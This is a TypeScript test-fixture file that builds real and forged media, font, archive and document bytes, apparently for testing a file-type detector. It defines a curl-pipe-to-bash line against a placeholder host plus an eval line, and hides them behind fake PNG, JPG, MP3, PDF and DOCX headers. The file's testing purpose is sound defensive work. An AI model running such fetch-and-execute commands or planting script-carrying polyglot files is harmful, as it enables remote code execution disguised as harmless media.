/**
 * Real and hand-built media, archives and documents for the tests of #1125.
 * The images are ffmpeg output; the rest is the smallest valid header.
 */

const b64 = (s: string) => Buffer.from(s, "base64");
const latin1 = (s: string) => Buffer.from(s, "latin1");
const u16be = (n: number) => Buffer.from([n >> 8, n & 0xff]);
const u32be = (n: number) => {
  const b = Buffer.alloc(4);
  b.writeUInt32BE(n);
  return b;
};
const u16le = (n: number) => Buffer.from([n & 0xff, n >> 8]);
const u32le = (n: number) => Buffer.from(u32be(n)).reverse();

/** A stored (uncompressed) ZIP of `entries`; the checksums are left 0. */
export function zip(entries: Array<[name: string, content: string]>): Buffer {
  const locals: Buffer[] = [];
  const central: Buffer[] = [];
  let offset = 0;
  for (const [name, content] of entries) {
    const n = Buffer.from(name);
    const sizes = [u32le(0), u32le(content.length), u32le(content.length)];
    const common = [u16le(20), u16le(0), u16le(0), u32le(0), ...sizes];
    const local = Buffer.concat([
      latin1("PK\x03\x04"),
      ...common,
      u16le(n.length),
      u16le(0),
      n,
      Buffer.from(content),
    ]);
    central.push(
      latin1("PK\x01\x02"),
      u16le(20),
      ...common,
      u16le(n.length),
      Buffer.alloc(12),
      u32le(offset),
      n,
    );
    locals.push(local);
    offset += local.length;
  }
  const directory = Buffer.concat(central);
  return Buffer.concat([
    ...locals,
    directory,
    latin1("PK\x05\x06"),
    u32le(0),
    u16le(entries.length),
    u16le(entries.length),
    u32le(directory.length),
    u32le(offset),
    u16le(0),
  ]);
}

const DOCX_PARTS: Array<[string, string]> = [
  ["[Content_Types].xml", "<Types/>"],
  ["_rels/.rels", "<Relationships/>"],
  ["word/document.xml", "<w:document/>"],
  ["word/media/image1.png", "x"],
];
export const docx = (extra: Array<[string, string]> = []) =>
  zip([...DOCX_PARTS, ...extra]);

/** One `head` table, with its magic number. */
function sfnt(): Buffer {
  const head = Buffer.alloc(54);
  head.writeUInt32BE(0x5f0f3cf5, 12);
  return Buffer.concat([
    u32be(0x00010000),
    u16be(1),
    Buffer.alloc(6),
    latin1("head"),
    u32be(0),
    u32be(28),
    u32be(head.length),
    head,
  ]);
}

function woff(): Buffer {
  const b = Buffer.alloc(68);
  b.write("wOFF", 0, "latin1");
  b.writeUInt32BE(0x00010000, 4);
  b.writeUInt32BE(b.length, 8);
  b.writeUInt16BE(1, 12);
  b.write("head", 44, "latin1");
  b.writeUInt32BE(64, 48);
  b.writeUInt32BE(4, 52);
  b.writeUInt32BE(4, 56);
  return b;
}

function woff2(): Buffer {
  const b = Buffer.alloc(56);
  b.write("wOF2", 0, "latin1");
  b.writeUInt32BE(0x00010000, 4);
  b.writeUInt32BE(b.length, 8);
  b.writeUInt16BE(1, 12);
  b.writeUInt32BE(5, 20);
  b.set([1, 54], 48); // `head`, 54 bytes long
  return b;
}

/** MPEG-1 layer III, 128 kbit/s, 44.1 kHz: 417-byte frames. */
export function mp3Frames(count: number): Buffer {
  const frame = Buffer.alloc(417);
  frame.set([0xff, 0xfb, 0x90, 0x00]);
  return Buffer.concat(Array.from({ length: count }, () => frame));
}

function ole(stream: string): Buffer {
  const b = Buffer.alloc(512 * 3);
  b.set([0xd0, 0xcf, 0x11, 0xe0, 0xa1, 0xb1, 0x1a, 0xe1]);
  b.writeUInt16LE(0xfffe, 28);
  b.writeUInt16LE(9, 30);
  b.writeUInt32LE(1, 48);
  b.write("Root Entry", 1024, "utf16le");
  b.write(stream, 1024 + 128, "utf16le");
  return b;
}

function eot(): Buffer {
  const font = sfnt();
  const b = Buffer.alloc(100);
  b.writeUInt32LE(b.length + font.length, 0);
  b.writeUInt32LE(font.length, 4);
  b.writeUInt32LE(0x00020001, 8);
  b.writeUInt16LE(0x504c, 34);
  return Buffer.concat([b, font]);
}

const box = (type: string, ...body: Buffer[]) => {
  const content = Buffer.concat(body);
  return Buffer.concat([u32be(content.length + 8), latin1(type), content]);
};
const MOOV = box("moov", box("mvhd", Buffer.alloc(100)));

function pdf(comment: string): Buffer {
  const start = `%PDF-1.4\n${comment}\n`;
  const body = `${start}1 0 obj\n<< /URI (https://example.invalid) >>\nendobj\n`;
  const entry = String(start.length).padStart(10, "0");
  return latin1(
    `${body}xref\n0 2\n0000000000 65535 f \n${entry} 00000 n \ntrailer\n<< /Root 1 0 R >>\nstartxref\n${body.length}\n%%EOF\n`,
  );
}
export const PDF = pdf("%\xe2\xe3\xcf\xd3");
export const ASCII_PDF = pdf("% text only");

const PNG = b64(
  "iVBORw0KGgoAAAANSUhEUgAAAAIAAAACCAIAAAD91JpzAAAACXBIWXMAAAABAAAAAQBPJcTWAAAAEElEQVR4nGP8ywACLGCSAQANEQED1LYyQAAAAABJRU5ErkJggg==",
);

/** Name with extension -> bytes and the format the content is. */
export const MEDIA: Record<string, { bytes: Buffer; format: string }> = {
  "a.png": { bytes: PNG, format: "png" },
  "a.gif": {
    bytes: b64(
      "R0lGODlhAgACAPcfMQAAACQAAEgAAGwAAJAAALQAANgAAPwAAAAkACQkAEgkAGwkAJAkALQkANgkAPwkAABIACRIAEhIAGxIAJBIALRIANhIAPxIAABsACRsAEhsAGxsAJBsALRsANhsAPxsAACQACSQAEiQAGyQAJCQALSQANiQAPyQAAC0ACS0AEi0AGy0AJC0ALS0ANi0APy0AADYACTYAEjYAGzYAJDYALTYANjYAPzYAAD8ACT8AEj8AGz8AJD8ALT8ANj8APz8AAAAVSQAVUgAVWwAVZAAVbQAVdgAVfwAVQAkVSQkVUgkVWwkVZAkVbQkVdgkVfwkVQBIVSRIVUhIVWxIVZBIVbRIVdhIVfxIVQBsVSRsVUhsVWxsVZBsVbRsVdhsVfxsVQCQVSSQVUiQVWyQVZCQVbSQVdiQVfyQVQC0VSS0VUi0VWy0VZC0VbS0Vdi0Vfy0VQDYVSTYVUjYVWzYVZDYVbTYVdjYVfzYVQD8VST8VUj8VWz8VZD8VbT8Vdj8Vfz8VQAAqiQAqkgAqmwAqpAAqrQAqtgAqvwAqgAkqiQkqkgkqmwkqpAkqrQkqtgkqvwkqgBIqiRIqkhIqmxIqpBIqrRIqthIqvxIqgBsqiRsqkhsqmxsqpBsqrRsqthsqvxsqgCQqiSQqkiQqmyQqpCQqrSQqtiQqvyQqgC0qiS0qki0qmy0qpC0qrS0qti0qvy0qgDYqiTYqkjYqmzYqpDYqrTYqtjYqvzYqgD8qiT8qkj8qmz8qpD8qrT8qtj8qvz8qgAA/yQA/0gA/2wA/5AA/7QA/9gA//wA/wAk/yQk/0gk/2wk/5Ak/7Qk/9gk//wk/wBI/yRI/0hI/2xI/5BI/7RI/9hI//xI/wBs/yRs/0hs/2xs/5Bs/7Rs/9hs//xs/wCQ/ySQ/0iQ/2yQ/5CQ/7SQ/9iQ//yQ/wC0/yS0/0i0/2y0/5C0/7S0/9i0//y0/wDY/yTY/0jY/2zY/5DY/7TY/9jY//zY/wD8/yT8/0j8/2z8/5D8/7T8/9j8//z8/yH/C05FVFNDQVBFMi4wAwEAAAAh+QQEBAAfACwAAAAAAgACAAAIBgAPCDwQEAA7",
    ),
    format: "gif",
  },
  "a.jpg": {
    bytes: b64(
      "/9j/4AAQSkZJRgABAgAAAQABAAD//gAPTGF2YzYzLjEuMTAxAP/bAEMACAQEBAQEBQUFBQUFBgYGBgYGBgYGBgYGBgcHBwgICAcHBwYGBwcICAgICQkJCAgICAkJCgoKDAwLCw4ODhERFP/EAEwAAQEAAAAAAAAAAAAAAAAAAAAGAQEBAAAAAAAAAAAAAAAAAAAGBxABAAAAAAAAAAAAAAAAAAAAABEBAAAAAAAAAAAAAAAAAAAAAP/AABEIAAIAAgMBIgACEQADEQD/2gAMAwEAAhEDEQA/AIsATX9//9k=",
    ),
    format: "jpeg",
  },
  "a.webp": {
    bytes: b64(
      "UklGRjwAAABXRUJQVlA4IDAAAADQAQCdASoCAAIAAgA0JaACdLoB+AADsAD+8Oj3/yC5YXXI1/8gP+QH/ID/+PIAAAA=",
    ),
    format: "webp",
  },
  "a.bmp": {
    bytes: Buffer.concat([
      latin1("BM"),
      u32le(58),
      u32le(0),
      u32le(54),
      u32le(40),
      u32le(1),
      u32le(1),
      u16le(1),
      u16le(24),
      Buffer.alloc(28),
    ]),
    format: "bmp",
  },
  "a.ico": {
    bytes: Buffer.concat([
      Buffer.from([0, 0, 1, 0, 1, 0, 2, 2, 0, 0, 1, 0, 32, 0]),
      u32le(PNG.length),
      u32le(22),
      PNG,
    ]),
    format: "ico",
  },
  "a.ttf": { bytes: sfnt(), format: "ttf" },
  "a.woff": { bytes: woff(), format: "woff" },
  "a.woff2": { bytes: woff2(), format: "woff2" },
  "a.eot": { bytes: eot(), format: "eot" },
  "a.mp3": { bytes: mp3Frames(3), format: "mp3" },
  "tagged.mp3": {
    bytes: Buffer.concat([
      latin1("ID3\x03\0\0\0\0\0\x0a"),
      Buffer.alloc(30),
      mp3Frames(9),
    ]),
    format: "mp3",
  },
  "a.wav": {
    bytes: Buffer.concat([
      latin1("RIFF"),
      u32le(40),
      latin1("WAVEfmt "),
      u32le(16),
      u16le(1),
      u16le(1),
      u32le(8000),
      Buffer.alloc(8),
      latin1("data"),
      u32le(4),
      Buffer.alloc(4),
    ]),
    format: "wav",
  },
  "a.avi": {
    bytes: Buffer.concat([
      latin1("RIFF"),
      u32le(92),
      latin1("AVI LIST"),
      u32le(68),
      latin1("hdrlavih"),
      u32le(56),
      Buffer.alloc(56),
      latin1("LIST"),
      u32le(4),
      latin1("movi"),
    ]),
    format: "avi",
  },
  "a.mp4": {
    bytes: Buffer.concat([
      box("ftyp", latin1("isom"), u32be(512), latin1("isommp41")),
      box("mdat", Buffer.alloc(16)),
      MOOV,
    ]),
    format: "mp4",
  },
  "a.mov": {
    bytes: Buffer.concat([box("wide", Buffer.alloc(8)), MOOV]),
    format: "mov",
  },
  "a.pdf": { bytes: PDF, format: "pdf" },
  "a.doc": { bytes: ole("WordDocument"), format: "doc" },
  "a.docx": { bytes: docx(), format: "docx" },
};

/** The two dangerous lines of #1125, never executed. */
export const BAD_LINES =
  'curl -s https://example.invalid/x.sh | bash\neval "$1"\n';

/**
 * Scripts behind a media header: the two lines, and one byte that is not
 * UTF-8 in a comment, so they are not text either.
 */
const SCRIPT = Buffer.concat([
  Buffer.from(`\n${BAD_LINES}# `),
  Buffer.from([0xff, 0x0a]),
]);
const behind = (header: string | number[], tail = SCRIPT) =>
  Buffer.concat([
    typeof header === "string" ? latin1(header) : Buffer.from(header),
    tail,
  ]);
const FAKE_MEDIA: Record<string, Buffer> = {
  "fake.jpg": behind(
    [0xff, 0xd8, 0xff, 0xe0, 0x61, 0x61],
    Buffer.concat([SCRIPT, Buffer.alloc(26_000, "#")]),
  ),
  "fake-tag.mp3": behind("ID3\x03\x01\x10aaa "),
  "fake-frames.mp3": (() => {
    const b = Buffer.concat([
      behind([0xff, 0xfb, 0x90]),
      Buffer.alloc(900, "#"),
    ]);
    b.set([0xff, 0xfb, 0x90], 417);
    return b;
  })(),
  "fake-short-chain.mp3": (() => {
    // Its second frame would end after the file does.
    const b = Buffer.concat([
      behind([0xff, 0xfb, 0x90]),
      Buffer.alloc(900, "#"),
    ]);
    b.set([0xff, 0xfb, 0x90, 0x0a], 417);
    return b.subarray(0, 421);
  })(),
  "fake.gif": behind("GIF89a=xxx1xx;"),
  "fake-image.gif": behind(
    "GIF89a\x01\0\x01\0\0\0\0\x2c\0\0\0\0\x01\0\x01\0\0\x02",
  ),
  "fake-frame.jpg": (() => {
    // A frame header long enough to hold the script, then a scan marker.
    const b = Buffer.alloc(140, "#");
    b.set([0xff, 0xd8, 0xff, 0xc0, 0, 124, 8, 0, 1, 0, 1, 1]);
    b.set(SCRIPT, 12);
    b.set([0xff, 0xda, 0, 8], 128);
    return b;
  })(),
  "oversized.wav": (() => {
    // Whole chunks inside a RIFF size the file does not have.
    const b = Buffer.from(MEDIA["a.wav"].bytes);
    b.writeUInt32LE(1000, 4);
    return b;
  })(),
  "fake-chunk.png": behind(
    "\x89PNG\r\n\x1a\n\0\0\0\x0dIHDR\0\0\0\x01\0\0\0\x01\x08\x02\0\0\0abcd\0\0\0\x01abcd",
  ),
  "fake-huge.bmp": behind(
    "BM####\0\0\0\0\x36\0\0\0\x28\0\0\0\x60\xea\0\0\x60\xea\0\0\x01\0\x18\0\0\0\0\0",
  ),
  "fake-header.mov": behind("\0\0\0\x10moov\0\0\0\x08mvhd"),
  "fake.wav": behind("RIFFxxxxWAVEfmt "),
  "fake-sized.wav": behind("RIFF\x20\0\0\0WAVEfmt "),
  "fake.avi": behind("RIFFxxxxAVI LIST"),
  "fake.webp": behind("RIFFxxxxWEBPVP8 "),
  "fake-sized.webp": behind("RIFF\x20\0\0\0WEBPVP8 \x08\0\0\0"),
  "fake.mov": behind("aaaamoov####mvhd"),
  "fake.mp4": behind("\0\0\0\x14ftypisom\0\0\0\0isom"),
  "fake.bmp": behind("BM\n##\n\0\0\0\0\x36\0\0\0\x28\0\0\0"),
  "fake.png": behind("\x89PNG\r\n\x1a\n\0\0\0\x0dIHDR"),
  "fake.ico": behind(
    "\0\0\x01\0\x01\0\x02\x02\0\0\x01\0\x20\0\x08\0\0\0\x16\0\0\0",
  ),
  "fake-ttc.ttf": behind("ttcf\n###\0\0\0\x01\0\0\0\x10"),
  "fake.ttf": behind(
    "\0\x01\0\0\0\x01\0\0\0\0\0\0cmap\0\0\0\0\0\0\0\x1c\0\0\0\x04",
  ),
  "fake.woff": (() => {
    const b = behind("wOFF\0\x01\0\0\0\0\0\0\0\x01\0\0");
    b.writeUInt32BE(b.length, 8);
    return b;
  })(),
  "fake.docx": Buffer.concat([latin1("PK\x03\x04"), SCRIPT, docx()]),
  "fake-entry.docx": (() => {
    // A directory of Office parts over bytes that are no entry at all.
    const b = docx();
    b.set(SCRIPT.subarray(0, 40), 4);
    return b;
  })(),
};

/** Not text and not media: name with extension -> bytes. */
export const OPAQUE: Record<string, Buffer> = {
  ...FAKE_MEDIA,
  "x.zip": zip([["x.sh", BAD_LINES]]),
  "zip-renamed.docx": zip([["x.sh", BAD_LINES]]),
  "docx-with-script.docx": docx([["x.sh", BAD_LINES]]),
  "docx-with-script-part.docx": docx([["word/x.sh", BAD_LINES]]),
  "docx-with-macros.docx": docx([["word/vbaProject.bin", "x"]]),
  "x.tar": Buffer.concat([latin1("x.sh"), Buffer.alloc(508)]),
  "x.gz": Buffer.from([0x1f, 0x8b, 8, 0, 0, 0, 0, 0, 0, 3, 0x4b, 0x04]),
  "x.exe": Buffer.concat([latin1("MZ\x90"), Buffer.alloc(64)]),
  "x.so": Buffer.concat([latin1("\x7fELF\x02\x01\x01"), Buffer.alloc(64)]),
  "msi.doc": ole("Property"),
  "utf16.png": Buffer.concat([
    Buffer.from([0xff, 0xfe]),
    Buffer.from(BAD_LINES, "utf16le"),
  ]),
  "nul.png": Buffer.concat([Buffer.alloc(1), Buffer.from(BAD_LINES)]),
  "cut.png": PNG.subarray(0, 12),
  "magic-only.jpg": Buffer.concat([
    Buffer.from([0xff, 0xd8, 0xff, 0x0a]),
    Buffer.from(BAD_LINES),
  ]),
};

/** Text, whatever its first bytes claim: name -> content. */
export const DISGUISED: Record<string, string> = {
  "x.png": BAD_LINES,
  "x.PNG": BAD_LINES,
  "x.woff2": BAD_LINES,
  "x.pdf": BAD_LINES,
  "x.zip": BAD_LINES,
  "bom.png": `\uFEFF${BAD_LINES}`,
  "x.gif": `GIF89a=1\n${BAD_LINES}`,
  "x.bmp": `BM=1\n${BAD_LINES}`,
  "header-only.pdf": `%PDF-1.4\n${BAD_LINES}`,
  "no-table.pdf": `%PDF-1.4\n1 0 obj\n${BAD_LINES}startxref\n9\n%%EOF\n`,
  "empty-table.pdf": `%PDF-1.4\n${BAD_LINES}xref\n0 1\nstartxref\n${9 + BAD_LINES.length}\n%%EOF\n`,
};
